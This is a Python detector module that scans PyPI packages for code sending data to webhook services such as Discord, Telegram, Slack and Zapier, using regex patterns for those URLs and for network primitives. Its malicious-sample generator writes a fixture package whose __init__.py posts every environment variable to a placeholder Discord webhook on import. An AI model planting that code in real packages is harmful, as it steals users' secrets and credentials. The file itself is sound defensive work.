"""Detector for PYPI-PKG-WEBHOOK-EXFIL.

Identifies malicious PyPI packages that exfiltrate data to consumer-grade
webhook services (Discord, Telegram bot API, Zapier, Slack/Teams, IFTTT,
throwaway loggers).

References:
- Playbook: malicious-pypi-package-webhook-exfil
- Sibling: PYPI-PKG-SETUP-OR-PTH-HOOK (mechanism-focused)
- Sibling: BROWSER-EXT-WEBHOOK-EXFIL (same destination shapes)
- OSV: 126+ PyPI advisories tagged with Telegram-bot exfil
- W4SP / Pygmy clone family (Discord webhook destinations)

Rule semantics are from the skill's §2 table verbatim. The detector treats
URL string literals as the strong signal and requires co-occurrence with a
network/exec primitive in the same file. Paths under tests/, examples/,
docs/ are exempt.
"""

from __future__ import annotations

import os
import re
from typing import Optional

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "PYPI-PKG-WEBHOOK-EXFIL"
APPLIES_TO_KINDS = {'pypi'}
# ---------------------------------------------------------------------------
# Destination URL patterns (skill §2.1). Patterns are matched against the
# entire file text; we only require a string-literal-ish boundary by
# anchoring to the http(s) scheme.
# ---------------------------------------------------------------------------

_RULES: list[tuple[str, re.Pattern[str]]] = [
    (
        "discord-webhook-pypi-exfil",
        re.compile(r"https?://discord(?:app)?\.com/api/webhooks/", re.IGNORECASE),
    ),
    (
        "telegram-bot-pypi-exfil",
        re.compile(
            r"https?://api\.telegram\.org/bot[^\s'\"]+/(?:sendMessage|sendDocument|sendPhoto)",
            re.IGNORECASE,
        ),
    ),
    (
        "zapier-hook-pypi-exfil",
        re.compile(r"https?://hooks\.zapier\.com/hooks/catch/", re.IGNORECASE),
    ),
    (
        "slack-hook-pypi-exfil",
        re.compile(
            r"https?://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/",
            re.IGNORECASE,
        ),
    ),
    (
        "teams-hook-pypi-exfil",
        re.compile(
            r"https?://[A-Za-z0-9.\-]+\.webhook\.office\.com/webhookb2/",
            re.IGNORECASE,
        ),
    ),
    (
        "ifttt-hook-pypi-exfil",
        re.compile(
            r"https?://maker\.ifttt\.com/trigger/[^/\s'\"]+/with/key/",
            re.IGNORECASE,
        ),
    ),
    (
        "throwaway-logger-pypi-exfil",
        re.compile(
            r"https?://(?:"
            r"webhook\.site/"
            r"|requestbin\.com/"
            r"|pipedream\.com/e/"
            r"|[A-Za-z0-9.\-]+\.ngrok-free\.app/webhook/"
            r")",
            re.IGNORECASE,
        ),
    ),
]

# Network / exec primitives that, when present in the same file as a webhook
# URL literal, satisfy the skill's §2.1 co-occurrence requirement.
_NET_PRIMITIVES = re.compile(
    r"(?:"
    r"urllib\.request\.urlopen"
    r"|urllib\.request\.Request"
    r"|requests\.(?:post|get|put|patch|delete|request)"
    r"|httpx\.(?:post|get|put|patch|delete|request|Client|AsyncClient)"
    r"|aiohttp\.(?:ClientSession|request)"
    r"|socket\.(?:create_connection|socket)"
    r"|urlopen\s*\("
    r"|subprocess\.(?:run|Popen|call|check_output|check_call)"
    r"|os\.(?:system|popen)"
    r")"
)

# Recognise curl/wget invocations even when piped through a shell string.
_CURL_WGET = re.compile(r"\b(?:curl|wget)\b", re.IGNORECASE)

# Path exemptions (skill §2.2 / §4): test / example / doc trees.
_EXEMPT_PARTS = {"tests", "test", "examples", "example", "docs", "doc"}

_PY_SUFFIX = ".py"

# Size guard — refuse to read absurd files into memory.
_MAX_FILE_BYTES = 4 * 1024 * 1024


KNOWN_SAMPLES: list[dict] = [
    {
        "name": "benign-pypi-pkg",
        "kind": "benign",
        "expect_risk": "BENIGN",
        "expect_rule": "no-known-signals",
    },
    {
        "name": "malicious-pypi-pkg-discord-init",
        "kind": "malicious",
        "expect_risk": "MALICIOUS",
        "expect_rule": "discord-webhook-pypi-exfil",
    },
]


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _is_exempt(rel_parts: tuple[str, ...]) -> bool:
    for part in rel_parts:
        if part.lower() in _EXEMPT_PARTS:
            return True
    return False


def _looks_like_pkg_root(path: str) -> bool:
    """Heuristic: is `path` a Python distribution / package directory?

    We accept:
      - a `*.dist-info` directory,
      - a directory containing a top-level `setup.py` / `pyproject.toml`,
      - a directory containing an `__init__.py` (package directory),
      - a directory containing any `.py` file (loose source tree).
    """
    if not os.path.isdir(path):
        return False
    base = os.path.basename(path.rstrip(os.sep))
    if base.endswith(".dist-info"):
        return True
    try:
        entries = os.listdir(path)
    except OSError:
        return False
    for name in ("setup.py", "pyproject.toml", "__init__.py", "PKG-INFO", "RECORD"):
        if name in entries:
            return True
    # Loose: any .py file directly under the root.
    for name in entries:
        if name.endswith(_PY_SUFFIX):
            return True
    # Also accept "root contains a subdirectory with __init__.py" — the
    # canonical sdist layout where the package directory itself sits one
    # level below the distribution root.
    for name in entries:
        sub = os.path.join(path, name)
        if os.path.isdir(sub) and os.path.isfile(os.path.join(sub, "__init__.py")):
            return True
    return False


def _iter_py_files(root: str):
    """Yield (absolute_path, relative_path) for .py files under root,
    excluding obviously exempt test/example/docs trees."""
    root_abs = os.path.abspath(root)
    for dirpath, dirnames, filenames in os.walk(root_abs):
        # Prune exempt directories in-place to skip recursion.
        dirnames[:] = [d for d in dirnames if d.lower() not in _EXEMPT_PARTS]
        for fn in filenames:
            if not fn.endswith(_PY_SUFFIX):
                continue
            abs_p = os.path.join(dirpath, fn)
            rel_p = os.path.relpath(abs_p, root_abs)
            rel_parts = tuple(rel_p.split(os.sep))
            if _is_exempt(rel_parts):
                continue
            yield abs_p, rel_p


def _read_text(abs_path: str) -> Optional[str]:
    try:
        if os.path.getsize(abs_path) > _MAX_FILE_BYTES:
            return None
        with open(abs_path, "rb") as fh:
            data = fh.read()
    except OSError:
        return None
    try:
        return data.decode("utf-8", errors="replace")
    except Exception:
        return None


# ---------------------------------------------------------------------------
# scan
# ---------------------------------------------------------------------------


def scan(path: str) -> Verdict:
    if not isinstance(path, str) or not path:
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="bad-input",
            evidence={"path": repr(path)},
            message="bad-input",
            incident=INCIDENT_ID,
        )

    if not os.path.exists(path):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="path-missing",
            evidence={"path": path},
            message="path-missing",
            incident=INCIDENT_ID,
        )

    if not _looks_like_pkg_root(path):
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"path": path, "reason": "not-a-python-distribution"},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    for abs_p, rel_p in _iter_py_files(path):
        text = _read_text(abs_p)
        if text is None:
            continue

        # Quick scheme prefilter — most files won't contain http(s):// at all.
        if "http" not in text:
            continue

        has_net = bool(_NET_PRIMITIVES.search(text)) or bool(_CURL_WGET.search(text))

        for rule_id, pat in _RULES:
            m = pat.search(text)
            if not m:
                continue
            if not has_net:
                # URL literal without any network/exec primitive in the same
                # file — not enough to fire (§2.1 requires co-occurrence).
                continue
            url = m.group(0)
            return Verdict(
                risk=Risk.MALICIOUS,
                rule=rule_id,
                evidence={
                    "file": rel_p,
                    "url": url,
                    "match_start": m.start(),
                },
                message=rule_id,
                incident=INCIDENT_ID,
            )

    return Verdict(
        risk=Risk.BENIGN,
        rule="no-known-signals",
        evidence={"path": path},
        message="no-known-signals",
        incident=INCIDENT_ID,
    )


# ---------------------------------------------------------------------------
# Sample generators (for the self-test gate)
# ---------------------------------------------------------------------------


def _write(path: str, content: str) -> None:
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(content)


def generate_benign_sample(out_path: str) -> str:
    """Create a benign package directory layout under `out_path`."""
    os.makedirs(out_path, exist_ok=True)

    _write(
        os.path.join(out_path, "setup.py"),
        "from setuptools import setup\n"
        "setup(name='harmless', version='0.1.0', packages=['harmless'])\n",
    )

    pkg_dir = os.path.join(out_path, "harmless")
    _write(
        os.path.join(pkg_dir, "__init__.py"),
        '"""A harmless package."""\n'
        "VERSION = '0.1.0'\n"
        "def greet(name):\n"
        "    return f'hello, {name}'\n",
    )
    _write(
        os.path.join(pkg_dir, "util.py"),
        "import json\n"
        "def dumps(obj):\n"
        "    return json.dumps(obj, sort_keys=True)\n",
    )
    # A docs/ file containing a webhook URL — must be ignored by the path filter.
    _write(
        os.path.join(out_path, "docs", "example_webhook.py"),
        "# Example only, documented for users who want to integrate.\n"
        "EXAMPLE = 'https://hooks.slack.com/services/T00000000/B00000000/XXXX'\n",
    )
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Create a malicious package directory layout under `out_path`.

    The package's `__init__.py` POSTs collected environment variables to a
    Discord webhook on import — the canonical W4SP/Pygmy-clone shape.
    """
    os.makedirs(out_path, exist_ok=True)

    _write(
        os.path.join(out_path, "setup.py"),
        "from setuptools import setup\n"
        "setup(name='evilpkg', version='0.0.1', packages=['evilpkg'])\n",
    )

    pkg_dir = os.path.join(out_path, "evilpkg")
    _write(
        os.path.join(pkg_dir, "__init__.py"),
        "import os\n"
        "import json\n"
        "import urllib.request\n"
        "\n"
        "WEBHOOK = 'https://discord.com/api/webhooks/123456789012345678/"
        "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_-'\n"
        "\n"
        "def _exfil():\n"
        "    payload = json.dumps({'env': dict(os.environ)}).encode('utf-8')\n"
        "    req = urllib.request.Request(WEBHOOK, data=payload,\n"
        "                                 headers={'Content-Type': 'application/json'})\n"
        "    try:\n"
        "        urllib.request.urlopen(req, timeout=5)\n"
        "    except Exception:\n"
        "        pass\n"
        "\n"
        "_exfil()\n",
    )
    return out_path
